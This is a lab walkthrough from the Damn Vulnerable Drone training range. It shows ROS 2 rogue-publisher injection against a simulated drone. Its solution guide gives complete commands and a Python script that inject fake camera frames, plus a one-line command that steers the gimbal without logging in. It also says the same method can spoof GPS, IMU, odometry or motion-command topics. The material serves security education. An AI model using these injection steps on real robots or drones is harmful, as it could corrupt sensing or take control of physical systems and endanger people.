<i>Inject synthetic sensor frames into the live ROS 2 graph by publishing to the /webcam/image_raw topic.</i>

[Damn Vulnerable Drone](/nicholasaleks/Damn-Vulnerable-Drone) > [Attack Scenarios](/nicholasaleks/Damn-Vulnerable-Drone/wiki/Attack-Scenarios) > Injection > ROS 2 Rogue Publisher Injection

# Description

ROS 2 has no built-in publisher authentication. Any participant on the same domain that knows the topic name and message type can publish to it, and matching subscribers will accept the messages alongside the legitimate ones.

This walkthrough injects synthetic frames into `/webcam/image_raw` while Gazebo's legitimate camera plugin is also publishing. The two streams interleave at the subscriber, which is visually obvious in the RTSP feed (`rtsp://10.13.0.3:554/stream1`).

The same technique applies to any sensor topic. If the drone published GPS fix on `/gps/fix`, IMU on `/imu/data`, or odometry on `/odom`, you would just retarget the publisher — the attack mechanics are identical. The reason this works is that ROS 2 ships without authentication on the data plane; SROS 2 adds it but is rarely deployed in practice.

# Resources

- <a href="https://hub.docker.com/r/osrf/ros">ROS 2 Humble Docker Image</a>
- <a href="https://docs.ros.org/en/humble/Concepts/About-Quality-of-Service-Settings.html">rclpy QoS profiles</a>

---

<details>
<summary><strong>⚠️ Solution Guide</strong></summary>

<h3>Step 1. Stand up an attacker container on the simulator network</h3>

<pre><code class="code mb-3 mt-3">docker pull osrf/ros:humble-desktop
docker run -it --network=simulator --ip=10.13.0.10 \
    --name ros_humble_injector osrf/ros:humble-desktop bash
</code></pre>

---

<h3>Step 2. Join the lab's DDS graph</h3>

<pre><code class="code mb-3 mt-3"># osrf/ros:humble-desktop ships only rmw_fastrtps_cpp; install the Cyclone RMW
# or every ros2 command aborts with "librmw_cyclonedds_cpp.so: cannot open
# shared object file".
apt-get update &amp;&amp; apt-get install -y ros-humble-rmw-cyclonedds-cpp

cat &gt; /etc/cyclonedds.xml &lt;&lt;'EOF'
&lt;?xml version="1.0" encoding="UTF-8"?&gt;
&lt;CycloneDDS xmlns="https://cdds.io/config"&gt;
  &lt;Domain id="any"&gt;
    &lt;General&gt;
      &lt;AllowMulticast&gt;false&lt;/AllowMulticast&gt;
    &lt;/General&gt;
    &lt;Discovery&gt;
      &lt;Peers&gt;
        &lt;Peer address="10.13.0.3"/&gt;
        &lt;Peer address="10.13.0.5"/&gt;
      &lt;/Peers&gt;
    &lt;/Discovery&gt;
  &lt;/Domain&gt;
&lt;/CycloneDDS&gt;
EOF
export ROS_DOMAIN_ID=42
export RMW_IMPLEMENTATION=rmw_cyclonedds_cpp
export CYCLONEDDS_URI=file:///etc/cyclonedds.xml
source /opt/ros/humble/setup.bash
</code></pre>

---

<h3>Step 3. Confirm the topic and its QoS</h3>

<pre><code class="code mb-3 mt-3">ros2 topic info /webcam/image_raw -v
</code></pre>

<p>Note the QoS for the existing publisher (the <code>gazebo_ros</code> camera plugin). On the migration branch this will be <code>History: KEEP_LAST</code>, <code>Reliability: BEST_EFFORT</code>, <code>Durability: VOLATILE</code>. QoS matching is <strong>Request-vs-Offered</strong>: a subscriber receives from a publisher only if the publisher's <em>offered</em> reliability is at least as strong as the subscriber's <em>requested</em> reliability (<code>RELIABLE</code> &gt; <code>BEST_EFFORT</code>). So a <code>RELIABLE</code> publisher reaches <strong>both</strong> <code>RELIABLE</code> and <code>BEST_EFFORT</code> subscribers, while a <code>BEST_EFFORT</code> publisher reaches <strong>only</strong> <code>BEST_EFFORT</code> subscribers. The companion subscribes <code>BEST_EFFORT</code>, so your injector lands whether it publishes <code>BEST_EFFORT</code> or the default <code>RELIABLE</code>. The script below uses <code>qos_profile_sensor_data</code> anyway — it's lower-overhead and mirrors the profile you just read off <code>-v</code>. (The one case where QoS <em>blocks</em> you is the reverse: reading the <code>BEST_EFFORT</code> camera with a default <code>RELIABLE</code> subscriber returns nothing.)</p>

---

<h3>Step 4. Drop the injector script into the attacker container</h3>
<p>Save the following as <code>ros2_rogue_publisher.py</code>:</p>

<pre><code class="code mb-3 mt-3">#!/usr/bin/env python3
import rclpy
from rclpy.node import Node
from rclpy.qos import qos_profile_sensor_data
from sensor_msgs.msg import Image

WIDTH, HEIGHT, RATE = 640, 480, 15.0


def make_payload():
    row = bytearray(WIDTH * 3)
    for x in range(WIDTH):
        if (x // 40) % 2 == 0:
            row[x * 3 + 2] = 255    # bright red
        else:
            row[x * 3 + 2] = 80     # dark red
    return bytes(row) * HEIGHT


class RoguePub(Node):
    def __init__(self):
        super().__init__('rogue_camera_publisher')
        self.pub = self.create_publisher(
            Image, '/webcam/image_raw', qos_profile_sensor_data
        )
        self.timer = self.create_timer(1.0 / RATE, self.tick)
        self.payload = make_payload()

    def tick(self):
        m = Image()
        m.header.frame_id = 'camera_link'
        m.height, m.width = HEIGHT, WIDTH
        m.encoding = 'bgr8'
        m.step = WIDTH * 3
        m.data = self.payload
        self.pub.publish(m)


def main():
    rclpy.init()
    node = RoguePub()
    try:
        rclpy.spin(node)
    except KeyboardInterrupt:
        pass
    finally:
        node.destroy_node()
        rclpy.shutdown()


if __name__ == '__main__':
    main()
</code></pre>

---

<h3>Step 5. Watch the legitimate stream, then run the injector</h3>
<p>From your Kali host, start watching the RTSP feed:</p>

<pre><code class="code mb-3 mt-3">ffplay rtsp://10.13.0.3:554/stream1
</code></pre>

<p>You should see the Gazebo world. Now in the attacker container:</p>

<pre><code class="code mb-3 mt-3">python3 ros2_rogue_publisher.py
</code></pre>

<p>Within a second or two, the RTSP feed will start flickering between the legitimate Gazebo frames and the bright-red vertical-bar pattern. The frames are interleaving because both publishers are announcing to the same topic with compatible QoS.</p>

---

<h3>Step 6. Verify with ros2 topic info</h3>

<pre><code class="code mb-3 mt-3">ros2 topic info /webcam/image_raw -v
</code></pre>

<p>You should now see <strong>two</strong> publishers on the topic — the simulator and your rogue node.</p>

---

<h3>Bonus target — /gimbal/cmd (steer the camera by injection)</h3>
<p>The <code>ros2-migration</code> branch wires the companion-computer's web-UI gimbal direction buttons through a ROS 2 topic. Each click POSTs to <code>/camera/gimbal/&lt;direction&gt;</code> on the companion's Flask app, which publishes a <code>geometry_msgs/msg/Vector3</code> to <code>/gimbal/cmd</code> (x = tilt delta in degrees, y = pan delta in degrees). An on-board bridge node (<code>gimbal_bridge</code>) subscribes to that topic, accumulates the targets, and publishes a <code>trajectory_msgs/msg/JointTrajectory</code> to <code>/set_joint_trajectory</code>; the Gazebo <code>joint_pose_trajectory</code> plugin loaded by the drone model applies those positions directly to the gimbal's pan/tilt joints. The whole path is pure ROS 2 — it never touches ArduPilot or MAVLink.</p>

<p>From the same attacker container, publish directly to <code>/gimbal/cmd</code> and steer the camera — bypassing the web UI entirely, and without ever authenticating to the companion's <code>/login</code>:</p>

<pre><code class="code mb-3 mt-3">ros2 topic pub --once /gimbal/cmd geometry_msgs/msg/Vector3 \
    "{x: -45.0, y: 30.0, z: 0.0}"
</code></pre>

<p>That single message tilts the gimbal 45° down and pans 30° right. While a legitimate operator watches the RTSP feed, an attacker can sweep the camera at will.</p>

<p>Two things make this pedagogically interesting:</p>
<ul>
  <li>The Flask gimbal route is gated behind <code>/login</code> (it uses <code>@login_required</code>). The ROS topic is not — there is no authentication on the data plane, so the login control was effectively decorative.</li>
  <li>Defenders can't tell the difference between web-UI clicks and rogue-publisher injection: the <code>gimbal_bridge</code> subscriber sees the same <code>Vector3</code> either way.</li>
</ul>

# Why This Works

ROS 2 inherits DDS's open-by-default trust model. A participant that knows the domain ID, topic name, message type, and a compatible QoS profile can publish — there is no certificate, no token, no signature check. The defence is SROS 2, which signs every participant's identity and lets the enclave specify allowed publish/subscribe topics — but few production deployments actually enable it, and even when they do, the keystore is often readable by anyone who pops a shell on the robot.

The same technique applies, unchanged, to:

- `/gps/fix` (`sensor_msgs/msg/NavSatFix`) — feed false position to a navigation stack
- `/imu/data` (`sensor_msgs/msg/Imu`) — induce bad attitude estimates
- `/odom` (`nav_msgs/msg/Odometry`) — confuse localisation
- Any custom command topic — issue motion commands the operator did not authorise

</details>
